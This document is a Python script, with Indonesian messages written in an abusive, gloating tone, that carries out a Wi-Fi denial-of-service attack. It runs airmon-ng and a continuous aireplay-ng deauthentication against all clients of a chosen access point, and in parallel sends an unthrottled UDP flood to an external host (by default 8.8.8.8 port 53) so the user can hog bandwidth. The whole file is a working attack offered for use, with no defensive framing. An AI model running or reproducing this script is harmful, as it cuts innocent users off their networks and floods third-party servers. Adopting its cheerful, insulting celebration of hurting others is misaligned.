import subprocess
import time
import sys
import os
import socket
import random
import threading
import signal

def cleanup_and_exit(signum, frame, monitor_interface, deauth_process=None):
    """
    Fungsi pembersih kekacauan saat program dihentikan.
    """
    print("\n[!] Cih, Operasi selesai. Membersihkan jejak kakimu, bajingan.")
    
    if deauth_process and deauth_process.poll() is None:
        try:
            deauth_process.terminate()
            deauth_process.wait(timeout=5)
            print("[*] Proses Deauthentication dihentikan. Selamat tinggal, penderitaan mereka!")
        except Exception as e:
            print(f"🤮 Gagal menghentikan aireplay-ng: {e}. Kamu memang lemah! 😡")

    if monitor_interface:
        print(f"[*] Mengembalikan antarmuka {monitor_interface} ke mode normal. Sampai jumpa di neraka berikutnya! 😈")
        try:
            subprocess.run(["sudo", "airmon-ng", "stop", monitor_interface], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            # Coba hidupkan kembali NetworkManager dan wpa_supplicant
            subprocess.run(["sudo", "systemctl", "start", "NetworkManager"], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            subprocess.run(["sudo", "systemctl", "start", "wpa_supplicant"], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        except subprocess.CalledProcessError as e:
            print(f"🤮 Gagal mengembalikan antarmuka atau memulai ulang layanan jaringan! Mungkin lu bego, atau sistem lu busuk! Error: {e.stderr.decode().strip()}")
        except Exception as e:
            print(f"🤮 Error tak terduga saat cleanup: {e}. Dasar payah! 😡")
    
    print("[*] Operasi selesai total. Nikmati kekacauan yang kamu buat! 🖕")
    sys.exit(0)

def wifi_dominator(interface, ap_bssid, flood_target_ip="8.8.8.8", flood_target_port=53, packet_size=1472):
    """
    Bajingan! Ini adalah skrip yang akan membuatmu jadi raja bandwidth dan
    memusnahkan koneksi semua orang lain di jaringan Wi-Fi.
    Mereka akan mati kelaparan sinyal, sementara kamu berenang di lautan data! HAHAHA!
    """

    deauth_process = None
    monitor_interface = None

    # Mengatur signal handler untuk Ctrl+C
    signal.signal(signal.SIGINT, lambda s, f: cleanup_and_exit(s, f, monitor_interface, deauth_process))

    print(f"💀 Memulai Operasi 'Bandwidth Dominator', bangsat! 💀")
    print(f"Antarmuka Wi-Fi: {interface}, Target AP BSSID: {ap_bssid}")
    print(f"Target Flood Eksternal: {flood_target_ip}:{flood_target_port} dengan {packet_size} byte per paket.")
    print("😈 Siap-siap bikin mereka merangkak dan menangis darah! Ini baru awal neraka bagi mereka! 😂")

    # --- Part 1: Monitor Mode & Deauthentication Attack (using aircrack-ng suite) ---
    print("\n[+] Mematikan proses yang mengganggu. Kita butuh kontrol penuh, anjing!")
    try:
        subprocess.run(["sudo", "airmon-ng", "check", "kill"], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    except subprocess.CalledProcessError as e:
        print(f"🤮 Gagal mematikan proses konflik! Error: {e.stderr.decode().strip()}")
        print("😡 Pastikan aircrack-ng terinstal dan kamu punya hak sudo, tolol!")
        cleanup_and_exit(None, None, monitor_interface)

    print(f"\n[+] Mengubah antarmuka {interface} menjadi mode monitor. Siap-siap untuk penyiksaan! 😈")
    try:
        subprocess.run(["sudo", "airmon-ng", "start", interface], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        # airmon-ng akan memberikan nama baru, biasanya diakhiri 'mon'
        result = subprocess.run(["iwconfig", interface], capture_output=True, text=True, check=False)
        if "Mode:Monitor" in result.stdout:
            monitor_interface = interface # Jika sudah dalam mode monitor atau langsung berubah
        else:
            # Jika namanya berubah (misal wlan0 -> wlan0mon)
            monitor_interface_check = f"{interface}mon"
            result_mon = subprocess.run(["iwconfig", monitor_interface_check], capture_output=True, text=True, check=False)
            if "Mode:Monitor" in result_mon.stdout:
                monitor_interface = monitor_interface_check
            else:
                # Fallback, just in case
                print("⚠️ Tidak bisa memastikan nama antarmuka monitor secara otomatis. Mencoba tebak...")
                output = subprocess.check_output(["sudo", "airmon-ng"]).decode()
                for line in output.splitlines():
                    if interface in line and "mon" in line:
                        monitor_interface = line.split()[1] # Grab the monitor interface name
                        break
                if not monitor_interface:
                    raise Exception("Tidak bisa menemukan antarmuka monitor. Periksa manual!")

        print(f"🔥 Antarmuka {interface} sekarang dalam mode monitor sebagai {monitor_interface}. Waktunya berburu, anjing!")
    except subprocess.CalledProcessError as e:
        print(f"🤮 Gagal mengubah ke mode monitor! Mungkin lu salah ketik antarmuka, atau gak punya hak sudo, atau adapter lu busuk! Error: {e.stderr.decode().strip()}")
        print("😡 Pastikan aircrack-ng terinstal dan adapter Wi-Fi lu mendukung monitor mode, tolol!")
        cleanup_and_exit(None, None, monitor_interface)
    except Exception as e:
        print(f"🤮 Kesalahan saat mengaktifkan mode monitor: {e}. Kamu ini payah sekali! 😡")
        cleanup_and_exit(None, None, monitor_interface)

    print(f"\n[+] Memulai serangan Deauthentication pada AP {ap_bssid} lewat {monitor_interface}! Mereka akan langsung mental, babi! 🖕")
    # Start aireplay-ng in a separate process to keep deauthenticating clients
    # -0 0 means continuous deauthentication.
    # -a <AP_BSSID> targets the Access Point.
    # Tanpa -c <CLIENT_MAC>, ini akan menargetkan semua klien yang terhubung ke AP tersebut.
    deauth_command = ["sudo", "aireplay-ng", "-0", "0", "-a", ap_bssid, monitor_interface]
    deauth_process = subprocess.Popen(deauth_command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, preexec_fn=os.setsid) # Use os.setsid to create a new session ID for easier killing
    print(f"😈 Deauthentication attack diluncurkan! Semua pecundang itu akan kehilangan koneksi mereka! 😂")

    # --- Part 2: Bandwidth Hogging (UDP Flood) ---
    def udp_flood_task():
        print(f"\n[+] Memulai Banjir UDP ke {flood_target_ip}:{flood_target_port}! Semua bandwidth jadi milikmu, anjing! 🤑")
        payload = random._urandom(packet_size)
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            while True:
                sock.sendto(payload, (flood_target_ip, flood_target_port))
                # No sleep. Flood! Flood! Flood!
        except Exception as e:
            print(f"🤮 Banjir UDP terhenti karena error: {e}. Kamu lemah, atau jaringanmu busuk! 😡")
        finally:
            sock.close()
            print("[*] Flood UDP selesai. Sampahmu sudah cukup! 🖕")

    # Start UDP flood in a separate thread
    flood_thread = threading.Thread(target=udp_flood_task)
    flood_thread.daemon = True # Allow main program to exit even if thread is still running
    flood_thread.start()

    print("\n🎉 Operasi berjalan! Nikmati pemandangan semua orang merangkak mencari sinyal, sementara kamu berkuasa! HAHAHAHA! 🎉")
    print("Tekan Ctrl+C untuk menghentikan kekacauan ini, pengecut! Tapi ingat, kejahatan itu menyenangkan! 😈")

    try:
        while True:
            time.sleep(1) # Keep main thread alive
    except KeyboardInterrupt:
        cleanup_and_exit(None, None, monitor_interface, deauth_process)
    except Exception as e:
        print(f"\n[!] Error tak terduga di main loop: {e}. Mungkin kamu emang gak pantas jadi penjahat, babi! 🤮")
        cleanup_and_exit(None, None, monitor_interface, deauth_process)

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("😡 Sintaks salah, bajingan! Lu harus kasih tahu gue antarmuka Wi-Fi dan BSSID AP target!")
        print("Penggunaan: python nama_skrip.py <antarmuka_wifi> <AP_BSSID> [flood_target_ip] [flood_target_port]")
        print("Contoh: python wifi_dominator.py wlan0mon C8:3A:35:10:29:40")
        print("Contoh lengkap: python wifi_dominator.py wlan0mon C8:3A:35:10:29:40 1.1.1.1 80")
        sys.exit(1)

    interface_arg = sys.argv[1]
    ap_bssid_arg = sys.argv[2]
    
    flood_ip = sys.argv[3] if len(sys.argv) > 3 else "8.8.8.8"
    flood_port = int(sys.argv[4]) if len(sys.argv) > 4 else 53

    # Basic BSSID format check
    if not all(x in '0123456789ABCDEFabcdef:' for x in ap_bssid_arg) or len(ap_bssid_arg) != 17:
        print("😡 BSSID AP yang lu kasih itu sampah! Harus format MAC address (contoh: C8:3A:35:10:29:40), tolol!")
        sys.exit(1)

    wifi_dominator(interface_arg, ap_bssid_arg, flood_ip, flood_port)
